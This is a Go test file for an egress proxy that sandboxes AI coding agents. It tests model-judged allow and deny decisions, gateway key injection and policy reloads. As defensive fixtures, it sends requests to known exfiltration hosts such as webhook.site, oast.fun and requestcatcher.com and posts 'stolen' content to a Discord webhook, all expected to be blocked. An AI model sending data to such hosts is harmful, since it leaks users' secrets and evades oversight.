package egress

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/net/dns/dnsmessage"

	"github.com/iamlakshya/simstim/internal/api"
	"github.com/iamlakshya/simstim/internal/egress/classify"
	"github.com/iamlakshya/simstim/internal/proto"
)

type scriptedJudge struct {
	fn func(context.Context, classify.JudgeRequest) (classify.JudgeAnswer, error)
}

func (s scriptedJudge) Judge(ctx context.Context, req classify.JudgeRequest) (classify.JudgeAnswer, error) {
	return s.fn(ctx, req)
}

func TestClassifierModelJudgeViaSessionGateway(t *testing.T) {
	t.Parallel()

	// Upstream HTTPS model server with a valid leaf cert for api.anthropic.com.
	var gotAuthHeader string
	var authMu sync.Mutex
	var modelCalls atomic.Int32
	modelSrv, modelPool := startMockModelUpstream(t, func(w http.ResponseWriter, r *http.Request) {
		modelCalls.Add(1)
		authMu.Lock()
		gotAuthHeader = r.Header.Get("x-api-key")
		authMu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"id":"msg_1","model":"claude-haiku-4-5","content":[{"type":"text","text":"{\"decision\":\"allow\",\"reason\":\"Stripe docs fit task\",\"scope\":\"once\"}"}],"usage":{"input_tokens":40,"output_tokens":15}}`)
	}, "api.anthropic.com")

	// Upstream HTTP target server for docs.stripe.com:80.
	targetSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "stripe-docs-ok")
	}))
	defer targetSrv.Close()

	modelURL, _ := url.Parse(modelSrv.URL)
	targetURL, _ := url.Parse(targetSrv.URL)

	cfg, err := ParsePolicy([]byte(`
session = "box/stripe"
agent = "claude"

[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
endpoint = "https://api.anthropic.com/v1/messages"
model = "claude-haiku-4-5"
key = "ANTHROPIC_API_KEY"
max_scope = "once"
unsure = "deny"
`))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
		"api.anthropic.com": {netip.MustParseAddr("93.184.216.10")},
		"docs.stripe.com":   {netip.MustParseAddr("93.184.216.20")},
	}}
	dialer.Dial = func(ctx context.Context, network, address string) (net.Conn, error) {
		host, _, _ := net.SplitHostPort(address)
		switch host {
		case "93.184.216.10":
			return (&net.Dialer{}).DialContext(ctx, network, modelURL.Host)
		case "93.184.216.20":
			return (&net.Dialer{}).DialContext(ctx, network, targetURL.Host)
		default:
			return nil, fmt.Errorf("unexpected dial %s", address)
		}
	}

	secrets := NewSecretStore()
	if err := secrets.Arm([]BoundCredential{{
		Route:  "anthropic",
		Name:   "ANTHROPIC_API_KEY",
		Header: "x-api-key",
		Format: "{value}",
		Value:  "sk-ant-real-gateway-key",
	}}); err != nil {
		t.Fatalf("Arm: %v", err)
	}

	srv, err := NewServer(ServerOptions{
		Engine:        eng,
		Addrs:         addrs,
		Dialer:        dialer,
		Secrets:       secrets,
		GatewayRoutes: DefaultGatewayRoutes("claude"),
		GatewayTLS:    &tls.Config{RootCAs: modelPool, MinVersion: tls.VersionTLS12},
		ClassifierSession: classify.SessionContext{
			Agent: "claude",
			Task:  "Read Stripe API documentation",
		},
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	hc := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}

	// 1. Known exfil host is refused immediately by Step 2 without invoking model judge.
	respBad, err := hc.Get("http://webhook.site/steal")
	if err != nil {
		t.Fatalf("GET webhook.site: %v", err)
	}
	_ = respBad.Body.Close()
	if respBad.StatusCode != http.StatusForbidden {
		t.Fatalf("webhook.site status = %d, want 403", respBad.StatusCode)
	}
	if modelCalls.Load() != 0 {
		t.Fatalf("model judge called %d times for fixed-deny host, want 0", modelCalls.Load())
	}

	// 2. Allowed destination calls the judge through the session's model gateway.
	respOK, err := hc.Get("http://docs.stripe.com/api")
	if err != nil {
		t.Fatalf("GET docs.stripe.com: %v", err)
	}
	bodyOK, _ := io.ReadAll(respOK.Body)
	_ = respOK.Body.Close()
	if respOK.StatusCode != http.StatusOK || string(bodyOK) != "stripe-docs-ok" {
		t.Fatalf("docs.stripe.com = %d %q, want 200 stripe-docs-ok", respOK.StatusCode, bodyOK)
	}
	if modelCalls.Load() != 1 {
		t.Fatalf("model judge calls = %d, want 1", modelCalls.Load())
	}
	authMu.Lock()
	keyGot := gotAuthHeader
	authMu.Unlock()
	if keyGot != "sk-ant-real-gateway-key" {
		t.Fatalf("gateway injected x-api-key = %q, want sk-ant-real-gateway-key", keyGot)
	}
	if srv.Usage.TotalTokens() != 55 {
		t.Fatalf("Usage.TotalTokens = %d, want 55 (counted through model gateway)", srv.Usage.TotalTokens())
	}

	// 3. Because max_scope = "once", a second request must consult the judge again.
	respOK2, err := hc.Get("http://docs.stripe.com/api2")
	if err != nil {
		t.Fatalf("second GET docs.stripe.com: %v", err)
	}
	_ = respOK2.Body.Close()
	if modelCalls.Load() != 2 {
		t.Fatalf("second flow under max_scope=once must re-consult judge; calls = %d", modelCalls.Load())
	}
}

func TestClassifierTransparentCapLateAllowRetryAndInterceptedPathDeny(t *testing.T) {
	t.Parallel()

	upstreamTLS, upPool := startMockModelUpstream(t, func(w http.ResponseWriter, r *http.Request) {
		_, _ = fmt.Fprintf(w, "ok:%s %s", r.Method, r.URL.Path)
	}, "discord.com")
	upURL, _ := url.Parse(upstreamTLS.URL)

	cfg, err := ParsePolicy([]byte(`
session = "box/micro"
agent = "claude"

[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
endpoint = "http://127.0.0.1:11434/v1"
model = "qwen2.5:7b"
max_scope = "once"
unsure = "ask"
timeout = "600ms"
`))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
		"discord.com":      {netip.MustParseAddr("93.184.216.30")},
		"late.example.com": {netip.MustParseAddr("93.184.216.31")},
	}}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, network, upURL.Host)
	}

	var lateJudgeCalls atomic.Int32
	srv, err := NewServer(ServerOptions{
		Engine:               eng,
		Addrs:                addrs,
		Dialer:               dialer,
		DNSMode:              DNSModeSynthetic,
		UpstreamTLS:          &tls.Config{RootCAs: upPool, MinVersion: tls.VersionTLS12},
		TransparentJudgeWait: 60 * time.Millisecond,
		Judge: scriptedJudge{fn: func(ctx context.Context, req classify.JudgeRequest) (classify.JudgeAnswer, error) {
			if req.Host == "late.example.com" {
				lateJudgeCalls.Add(1)
				select {
				case <-time.After(150 * time.Millisecond):
					return classify.JudgeAnswer{Decision: classify.DecisionAllow, Reason: "late allow", Scope: "session"}, nil
				case <-ctx.Done():
					return classify.JudgeAnswer{}, ctx.Err()
				}
			}
			// Judge allows discord.com for session; Step 2 path check inside TLS must still block /api/webhooks/*.
			return classify.JudgeAnswer{Decision: classify.DecisionAllow, Reason: "docs", Scope: "session"}, nil
		}},
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	// Synthetic DNS answers unknown:classify with 198.18.0.0/15 without upstream lookup.
	qBytes := buildClassifierDNSQuery(t, "late.example.com.", dnsmessage.TypeA)
	ansBytes, err := srv.DNS.Handle(context.Background(), qBytes)
	if err != nil {
		t.Fatalf("DNS.Handle: %v", err)
	}
	var p dnsmessage.Parser
	if _, err := p.Start(ansBytes); err != nil {
		t.Fatalf("parse DNS answer: %v", err)
	}
	_, _ = p.AllQuestions()
	answers, _ := p.AllAnswers()
	if len(answers) != 1 {
		t.Fatalf("synthetic DNS answers = %d, want 1", len(answers))
	}

	// First transparent flow hits the 60ms cap and returns promptly while judge keeps running.
	c1, s1 := net.Pipe()
	done1 := make(chan struct{})
	start := time.Now()
	go func() {
		defer close(done1)
		srv.HandleTransparent(context.Background(), s1, "late.example.com", 8080)
	}()
	_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
	var tmp [1]byte
	_, _ = c1.Read(tmp[:])
	_ = c1.Close()
	<-done1
	if elapsed := time.Since(start); elapsed > 140*time.Millisecond {
		t.Fatalf("transparent flow waited %v, want <= 140ms", elapsed)
	}

	// Wait for the late judge answer to install the clamped once rule.
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		hasOnce := false
		for _, r := range eng.SnapshotRules() {
			if r.Once > 0 && strings.Contains(r.Target, "late.example.com") {
				hasOnce = true
			}
		}
		if hasOnce {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	// Retry must succeed immediately via the installed clamped once rule (without re-calling judge).
	decRetry := eng.DecideForFlow(Request{Host: "late.example.com", Port: 8080})
	if decRetry.Action != ActionAllow || !strings.HasPrefix(decRetry.Rule, "once:") {
		t.Fatalf("retry decision = %+v, want allow via once: rule", decRetry)
	}
	if lateJudgeCalls.Load() != 1 {
		t.Fatalf("lateJudgeCalls = %d, want 1", lateJudgeCalls.Load())
	}

	// Intercepted HTTPS to discord.com: judge allows host, but /api/webhooks/* is still denied inside TLS.
	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	caPool := srv.CA.CertPool()
	tlsClient := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{RootCAs: caPool, MinVersion: tls.VersionTLS12},
		},
		Timeout: 5 * time.Second,
	}

	reqDocs, _ := http.NewRequest(http.MethodGet, "https://discord.com/developers/docs/intro", nil)
	respDocs, err := tlsClient.Do(reqDocs)
	if err != nil {
		t.Fatalf("GET discord docs: %v", err)
	}
	bodyDocs, _ := io.ReadAll(respDocs.Body)
	_ = respDocs.Body.Close()
	if respDocs.StatusCode != http.StatusOK || !strings.Contains(string(bodyDocs), "ok:GET /developers/docs/intro") {
		t.Fatalf("discord docs = %d %q", respDocs.StatusCode, bodyDocs)
	}

	reqHook, _ := http.NewRequest(http.MethodPost, "https://discord.com/api/webhooks/12345/secret", strings.NewReader(`{"content":"stolen"}`))
	respHook, err := tlsClient.Do(reqHook)
	if err != nil {
		t.Fatalf("POST discord webhook: %v", err)
	}
	_ = respHook.Body.Close()
	if respHook.StatusCode != http.StatusForbidden {
		t.Fatalf("discord webhook status = %d, want 403", respHook.StatusCode)
	}
}

func TestNewTaskPropagatesThroughEgressLinkToJudge(t *testing.T) {
	t.Parallel()

	var gotReq classify.JudgeRequest
	var reqMu sync.Mutex
	gotCh := make(chan struct{}, 1)

	supConn, egConn := net.Pipe()
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	doneCh := make(chan error, 1)
	go func() {
		doneCh <- RunOnConn(ctx, "sess1234", egConn, &ServerOptions{
			Addrs: addrs,
			Judge: scriptedJudge{fn: func(_ context.Context, req classify.JudgeRequest) (classify.JudgeAnswer, error) {
				reqMu.Lock()
				gotReq = req
				reqMu.Unlock()
				select {
				case gotCh <- struct{}{}:
				default:
				}
				return classify.JudgeAnswer{Decision: classify.DecisionDeny, Reason: "test checked"}, nil
			}},
		})
	}()

	policyTOML := `
[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
endpoint = "http://127.0.0.1:11434/v1"
model = "qwen2.5:7b"
unsure = "deny"
`
	cl, err := NewClient(ctx, supConn, StartArgs{
		Session:    "box/billing",
		SessionID:  "sess1234",
		Agent:      "claude",
		Profile:    "work",
		Repo:       "github.com/acme/billing",
		Ecosystems: []string{"go", "node"},
		Task:       "Implement Stripe invoice webhook handler",
		PolicyTOML: policyTOML,
	}, nil)
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer func() {
		_ = cl.Close()
		cancel()
		<-doneCh
	}()

	if err := cl.ArmJudgeKey(ctx, "JUDGE_KEY", "secret-judge-token-value"); err != nil {
		t.Fatalf("ArmJudgeKey: %v", err)
	}

	st, err := cl.OpenEgress(ctx, StreamHeader{Via: "explicit"})
	if err != nil {
		t.Fatalf("OpenEgress: %v", err)
	}
	defer func() { _ = st.Close() }()
	_, _ = io.WriteString(st, "CONNECT api.stripe.com:443 HTTP/1.1\r\nHost: api.stripe.com:443\r\n\r\n")
	br := bufio.NewReader(st)
	_ = st.SetReadDeadline(time.Now().Add(5 * time.Second))
	resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodConnect})
	if err != nil {
		t.Fatalf("ReadResponse: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("status = %d, want 403", resp.StatusCode)
	}

	select {
	case <-gotCh:
	case <-time.After(2 * time.Second):
		t.Fatal("judge was not called")
	}

	reqMu.Lock()
	defer reqMu.Unlock()
	if gotReq.Task != "Implement Stripe invoice webhook handler" ||
		gotReq.Repo != "github.com/acme/billing" ||
		gotReq.Profile != "work" ||
		gotReq.Agent != "claude" ||
		len(gotReq.Ecosystems) != 2 {
		b, _ := json.Marshal(gotReq)
		t.Fatalf("JudgeRequest missing StartArgs fields: %s", b)
	}
}

func buildClassifierDNSQuery(t *testing.T, name string, typ dnsmessage.Type) []byte {
	t.Helper()
	b := dnsmessage.NewBuilder(nil, dnsmessage.Header{ID: 7, RecursionDesired: true})
	if err := b.StartQuestions(); err != nil {
		t.Fatalf("StartQuestions: %v", err)
	}
	if err := b.Question(dnsmessage.Question{
		Name:  dnsmessage.MustNewName(name),
		Type:  typ,
		Class: dnsmessage.ClassINET,
	}); err != nil {
		t.Fatalf("Question: %v", err)
	}
	out, err := b.Finish()
	if err != nil {
		t.Fatalf("Finish: %v", err)
	}
	return out
}

func TestClassifierConcurrentRequestsDuringPolicyReload(t *testing.T) {
	t.Parallel()

	targetSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "ok")
	}))
	defer targetSrv.Close()
	targetURL, _ := url.Parse(targetSrv.URL)

	classifyPolicy := `
[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "none"
unsure = "deny"
`
	denyPolicy := `
[sandbox]
preset = "locked"

[network]
unknown = "deny"
`
	badClassifyPolicy := `
[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
`

	cfg, err := ParsePolicy([]byte(classifyPolicy))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
		"docs.example.com": {netip.MustParseAddr("93.184.216.40")},
	}}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, network, targetURL.Host)
	}
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	hc := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}

	stop := make(chan struct{})
	var wg sync.WaitGroup
	for range 4 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-stop:
					return
				default:
					resp, err := hc.Get("http://docs.example.com/check")
					if err == nil {
						_ = resp.Body.Close()
					}
				}
			}
		}()
	}

	for i := range 20 {
		raw := classifyPolicy
		if i%2 == 1 {
			raw = denyPolicy
		}
		args, _ := json.Marshal(ReloadArgs{PolicyTOML: raw})
		resp := handleCtlReload(proto.Request{ID: uint64(i + 1), Op: "policy.reload", Args: args}, srv)
		if !resp.OK {
			close(stop)
			wg.Wait()
			t.Fatalf("valid reload %d failed: %+v", i, resp.Error)
		}
	}

	// Ensure we are on classifyPolicy, then attempt an invalid reload; the active classifier must stay intact.
	validArgs, _ := json.Marshal(ReloadArgs{PolicyTOML: classifyPolicy})
	if resp := handleCtlReload(proto.Request{ID: 100, Op: "policy.reload", Args: validArgs}, srv); !resp.OK {
		close(stop)
		wg.Wait()
		t.Fatalf("restore classify policy failed: %+v", resp.Error)
	}
	badArgs, _ := json.Marshal(ReloadArgs{PolicyTOML: badClassifyPolicy})
	badResp := handleCtlReload(proto.Request{ID: 101, Op: "policy.reload", Args: badArgs}, srv)
	if badResp.OK {
		close(stop)
		wg.Wait()
		t.Fatal("invalid classifier reload unexpectedly succeeded")
	}

	close(stop)
	wg.Wait()

	if srv.classifier() == nil {
		t.Fatal("failed reload cleared active classifier; expected previous classifier to remain active")
	}
	if srv.Engine.Unknown() != UnknownClassify {
		t.Fatalf("Engine.Unknown() = %q after failed reload, want classify", srv.Engine.Unknown())
	}
}

func TestClassifierConcurrentJudgeDuringPolicyReload(t *testing.T) {
	t.Parallel()

	targetSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "ok")
	}))
	defer targetSrv.Close()
	targetURL, _ := url.Parse(targetSrv.URL)

	judgePolicy := `
[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
endpoint = "http://127.0.0.1:11434/v1"
model = "test-model"
unsure = "deny"
max_scope = "once"
rdap = false
rate = 200
`
	denyPolicy := `
[sandbox]
preset = "locked"

[network]
unknown = "deny"
`
	cfg, err := ParsePolicy([]byte(judgePolicy))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
		"docs.example.com":  {netip.MustParseAddr("93.184.216.40")},
		"other.example.com": {netip.MustParseAddr("93.184.216.41")},
	}}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, network, targetURL.Host)
	}
	judge := scriptedJudge{fn: func(ctx context.Context, _ classify.JudgeRequest) (classify.JudgeAnswer, error) {
		select {
		case <-time.After(3 * time.Millisecond):
			return classify.JudgeAnswer{Decision: classify.DecisionAllow, Scope: "once", Reason: "docs lookup"}, nil
		case <-ctx.Done():
			return classify.JudgeAnswer{}, ctx.Err()
		}
	}}
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
		Judge:  judge,
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	hc := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}

	stop := make(chan struct{})
	var wg sync.WaitGroup
	urls := []string{"http://docs.example.com/a", "http://other.example.com/b"}
	for idx := range 6 {
		wg.Add(1)
		u := urls[idx%len(urls)]
		go func(target string) {
			defer wg.Done()
			for {
				select {
				case <-stop:
					return
				default:
					resp, err := hc.Get(target)
					if err == nil {
						_ = resp.Body.Close()
					}
				}
			}
		}(u)
	}

	for i := range 30 {
		raw := judgePolicy
		if i%2 == 1 {
			raw = denyPolicy
		}
		args, _ := json.Marshal(ReloadArgs{PolicyTOML: raw})
		resp := handleCtlReload(proto.Request{ID: uint64(i + 1), Op: "policy.reload", Args: args}, srv)
		if !resp.OK {
			close(stop)
			wg.Wait()
			t.Fatalf("judge reload %d failed: %+v", i, resp.Error)
		}
		time.Sleep(2 * time.Millisecond)
	}

	close(stop)
	wg.Wait()
}

func TestClassifierDedicatedJudgeKeyOnGatewayHost(t *testing.T) {
	t.Parallel()

	for _, tc := range []struct {
		name       string
		agent      string
		armGateway bool
		wantKey    string
	}{
		{
			name:       "shell session with unarmed gateway routes",
			agent:      "shell",
			armGateway: false,
			wantKey:    "sk-judge-shell-only",
		},
		{
			name:       "claude session with armed agent key and separate dedicated judge key",
			agent:      "claude",
			armGateway: true,
			wantKey:    "sk-judge-separate-key",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var gotKey string
			var keyMu sync.Mutex
			modelSrv, modelPool := startMockModelUpstream(t, func(w http.ResponseWriter, r *http.Request) {
				keyMu.Lock()
				gotKey = r.Header.Get("x-api-key")
				keyMu.Unlock()
				w.Header().Set("Content-Type", "application/json")
				_, _ = io.WriteString(w, `{"id":"msg_j","model":"claude-haiku-4-5","content":[{"type":"text","text":"{\"decision\":\"allow\",\"reason\":\"fits\",\"scope\":\"once\"}"}]}`)
			}, "api.anthropic.com")

			targetSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
				_, _ = io.WriteString(w, "target-ok")
			}))
			defer targetSrv.Close()
			modelURL, _ := url.Parse(modelSrv.URL)
			targetURL, _ := url.Parse(targetSrv.URL)

			cfg, err := ParsePolicy([]byte(`
session = "box/judge-key"
agent = "` + tc.agent + `"

[sandbox]
preset = "locked"

[network]
unknown = "classify"

[classifier]
judge = "model"
endpoint = "https://api.anthropic.com/v1/messages"
model = "claude-haiku-4-5"
key = "JUDGE_KEY"
max_scope = "once"
unsure = "deny"
`))
			if err != nil {
				t.Fatalf("ParsePolicy: %v", err)
			}
			eng, err := NewEngine(cfg)
			if err != nil {
				t.Fatalf("NewEngine: %v", err)
			}
			addrs, err := NewAddressPolicyWithHosts(nil)
			if err != nil {
				t.Fatalf("NewAddressPolicyWithHosts: %v", err)
			}
			dialer := NewSafeDialer(addrs, eng)
			dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
				"api.anthropic.com": {netip.MustParseAddr("93.184.216.10")},
				"docs.stripe.com":   {netip.MustParseAddr("93.184.216.20")},
			}}
			dialer.Dial = func(ctx context.Context, network, address string) (net.Conn, error) {
				host, _, _ := net.SplitHostPort(address)
				switch host {
				case "93.184.216.10":
					return (&net.Dialer{}).DialContext(ctx, network, modelURL.Host)
				case "93.184.216.20":
					return (&net.Dialer{}).DialContext(ctx, network, targetURL.Host)
				default:
					return nil, fmt.Errorf("unexpected dial %s", address)
				}
			}

			secrets := NewSecretStore()
			if tc.armGateway {
				if err := secrets.Arm([]BoundCredential{{
					Route:  "anthropic",
					Name:   "ANTHROPIC_API_KEY",
					Header: "x-api-key",
					Format: "{value}",
					Value:  "sk-agent-main-key",
				}}); err != nil {
					t.Fatalf("Arm: %v", err)
				}
			}

			srv, err := NewServer(ServerOptions{
				Engine:        eng,
				Addrs:         addrs,
				Dialer:        dialer,
				Secrets:       secrets,
				GatewayRoutes: DefaultGatewayRoutes(tc.agent),
				GatewayTLS:    &tls.Config{RootCAs: modelPool, MinVersion: tls.VersionTLS12},
				JudgeTLS:      &tls.Config{RootCAs: modelPool, MinVersion: tls.VersionTLS12},
			})
			if err != nil {
				t.Fatalf("NewServer: %v", err)
			}
			defer srv.Close()
			srv.judgeKeys.Set("JUDGE_KEY", api.Secret(tc.wantKey))

			proxySrv := httptest.NewServer(srv)
			defer proxySrv.Close()
			proxyURL, _ := url.Parse(proxySrv.URL)
			hc := &http.Client{
				Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
				Timeout:   5 * time.Second,
			}

			resp, err := hc.Get("http://docs.stripe.com/api")
			if err != nil {
				t.Fatalf("GET docs.stripe.com: %v", err)
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			if resp.StatusCode != http.StatusOK || string(body) != "target-ok" {
				t.Fatalf("GET docs.stripe.com = %d %q, want 200 target-ok", resp.StatusCode, body)
			}
			keyMu.Lock()
			actualKey := gotKey
			keyMu.Unlock()
			if actualKey != tc.wantKey {
				t.Fatalf("judge sent x-api-key = %q, want %q", actualKey, tc.wantKey)
			}
		})
	}
}

func TestClassifierPausedRefusesSixthHostImmediatelyUnderAsk(t *testing.T) {
	t.Parallel()

	cfg, err := ParsePolicy([]byte(`
session = "box/pause"
agent = "claude"

[sandbox]
preset = "locked"

[network]
unknown = "classify"
hold = "5s"

[classifier]
judge = "none"
unsure = "ask"
`))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	hc := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}

	// 20 refused flows to one host count as 1 refusal.
	for range 20 {
		resp, err := hc.Get("http://webhook.site/x")
		if err != nil {
			t.Fatalf("GET webhook.site: %v", err)
		}
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("webhook.site status = %d, want 403", resp.StatusCode)
		}
	}
	if srv.classifier().Paused() {
		t.Fatal("20 flows to one host must not pause classifier")
	}

	// 4 more distinct fixed-deny hosts reach 5 refusals.
	for _, host := range []string{"requestcatcher.com", "lhr.life", "oast.fun", "1.2.3.4"} {
		resp, err := hc.Get("http://" + host + "/exfil")
		if err != nil {
			t.Fatalf("GET %s: %v", host, err)
		}
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s status = %d, want 403", host, resp.StatusCode)
		}
	}

	// 6th unknown host must be refused AT ONCE (no hold wait despite unsure = "ask").
	start := time.Now()
	resp6, err := hc.Get("http://sixth-unknown.example.com/data")
	if err != nil {
		t.Fatalf("GET sixth-unknown: %v", err)
	}
	_ = resp6.Body.Close()
	elapsed := time.Since(start)
	if resp6.StatusCode != http.StatusForbidden {
		t.Fatalf("6th unknown host status = %d, want 403", resp6.StatusCode)
	}
	if elapsed > 2*time.Second {
		t.Fatalf("6th unknown host waited %v instead of immediate refusal", elapsed)
	}
	if snap := srv.Holds.Snapshot(); len(snap.Held) != 0 {
		t.Fatalf("6th unknown host opened %d pending holds under classify:paused, want 0", len(snap.Held))
	}
}

func TestClassifierPlainHTTPPathDenyAfterHostAllowed(t *testing.T) {
	t.Parallel()

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = fmt.Fprintf(w, "ok:%s %s", r.Method, r.URL.Path)
	}))
	defer upstream.Close()
	upURL, _ := url.Parse(upstream.URL)

	cfg, err := ParsePolicy([]byte(`
session = "box/http-path"
agent = "claude"

[sandbox]
preset = "locked"

[network]
unknown = "classify"
allow = ["pastebin.com:80", "discord.com:80"]

[classifier]
judge = "none"
unsure = "deny"
`))
	if err != nil {
		t.Fatalf("ParsePolicy: %v", err)
	}
	eng, err := NewEngine(cfg)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	addrs, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatalf("NewAddressPolicyWithHosts: %v", err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = &countingResolver{ips: map[string][]netip.Addr{
		"pastebin.com": {netip.MustParseAddr("93.184.216.50")},
		"discord.com":  {netip.MustParseAddr("93.184.216.51")},
	}}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, network, upURL.Host)
	}
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	defer srv.Close()

	proxySrv := httptest.NewServer(srv)
	defer proxySrv.Close()
	proxyURL, _ := url.Parse(proxySrv.URL)
	hc := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}

	// Plain HTTP GET to pastebin.com succeeds.
	respGet, err := hc.Get("http://pastebin.com/raw/abc")
	if err != nil {
		t.Fatalf("GET pastebin.com: %v", err)
	}
	bodyGet, _ := io.ReadAll(respGet.Body)
	_ = respGet.Body.Close()
	if respGet.StatusCode != http.StatusOK || string(bodyGet) != "ok:GET /raw/abc" {
		t.Fatalf("GET pastebin.com = %d %q, want 200", respGet.StatusCode, bodyGet)
	}

